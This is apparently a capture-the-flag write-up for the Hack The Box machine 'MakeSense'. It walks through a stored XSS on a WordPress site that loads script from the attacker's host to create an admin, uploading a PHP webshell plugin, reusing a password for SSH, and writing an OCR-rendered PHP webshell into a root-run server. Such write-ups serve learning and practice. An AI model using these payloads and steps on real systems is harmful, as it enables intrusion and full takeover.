---
layout: post
title:  "MakeSense"
date:   2026-12-08 10:43:10 -0500
categories: HTB-machine linux medium
tags: HTB CTF writeup wordpress xss aes-gcm password-reuse ocr tesseract
---

{% raw %}
## Recon

I started with an nmap scan. Only two ports matter here:

```text
22/tcp  open  ssh    OpenSSH 9.6p1 Ubuntu
443/tcp open  https  Apache 2.4.58 (WordPress, vhost makesense.htb)
```

The site on 443 is WordPress with a custom theme called "webagency". I added `makesense.htb` to `/etc/hosts` to reach it.

Later, on the box itself, I also found a service listening only on localhost, port 8001. It is a PHP built-in server with HTTP Basic auth ("OCR Protected"), and it runs as root. That one is for the root part.

## Foothold

### Leaked AES key and unescaped output

The theme registers two AJAX actions that anyone can call without logging in: `submit_contact_form` and `save_voice_results`. The second one takes an encrypted payload.

The theme JavaScript (`whisper-wrapper.js`) has the encryption key hardcoded in it, so we can encrypt our own payloads the same way the client does:

```javascript
// key = SHA-256("bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI")
// payload = base64(IV[12] || AES-GCM-ciphertext || tag)
```

Then there is the bug. In `functions.php`, the admin review page prints the transcription and the summary without escaping them:

```php
nl2br($transcription)
echo $summary   // no esc_html
```

So whatever we store in the transcription runs as HTML in the admin's browser. This is a stored XSS.

### Exploit chain

The steps were:

```bash
# 1. nopriv AJAX: submit_contact_form (returns post_id), save_voice_results (encrypted_payload)
# 2. Replicate client AES-GCM crypto, encrypt payload:
#    transcription = <script src=http://KALI:8000/x.js></script>
# 3. Admin bot (Selenium headless Chrome as 'admin') opens:
#    wp-admin/edit.php?post_type=contact_submission -> XSS fires in admin session
# 4. x.js creates new admin via wp-admin/user-new.php (svcaudit)
# 5. Login as svcaudit -> upload malicious plugin (PHP webshell) -> RCE www-data
```

First I called `submit_contact_form` to get a `post_id`. Then I encrypted my script tag with the leaked key and sent it with `save_voice_results`. I served `x.js` from my Kali box on port 8000.

There is an admin bot (headless Chrome with Selenium) that logs in as admin and opens the contact submissions list. When it loaded my entry, the script ran in the admin session. My `x.js` used `wp-admin/user-new.php` to create a new admin user called `svcaudit`.

After that I logged in as `svcaudit` and uploaded a malicious plugin with a PHP webshell. That gave me code execution as `www-data`.

## User

This WordPress uses SQLite (`wp-content/database/.ht.sqlite`), but `wp-config.php` still had credentials in it:

```text
walter:JbhHDAEgXvri3!
```

I tried the same password over SSH and it worked, so walter reuses it.

```bash
ssh walter@TARGET
cat user.txt
```

## Root

### Finding the OCR app

The service on `127.0.0.1:8001` is started by root with `php -S` from `/root/ocr4` (through `/root/.scripts/start_ocr4.sh`). The HTTP Basic login is checked against the system accounts with PAM, so walter's SSH password works there too:

```text
walter:JbhHDAEgXvri3!  ->  200
```

### Abusing "Save as"

The app takes a canvas image as a PNG data URL and runs tesseract on it. Then "Save as" writes the result to `saved/<filename>` as root.

The filename sanitizer removes shell characters, so there is no command injection. But it still allows the `.php` extension. And `saved/` is inside the docroot of the root `php -S` server, so a `.php` file there gets executed as root.

The plan:

1. Render the text `<?php system($_GET[0]);?>` as a clean monospace image.
2. Submit the PNG, and tesseract reads it back exactly.
3. Save it as `shell.php`.

Then I called it with curl:

```bash
curl -u 'walter:JbhHDAEgXvri3!' 'http://127.0.0.1:8001/saved/shell.php?0=cat+/root/root.txt'
```

The command ran as root, which gave me the root flag.
{% endraw %}
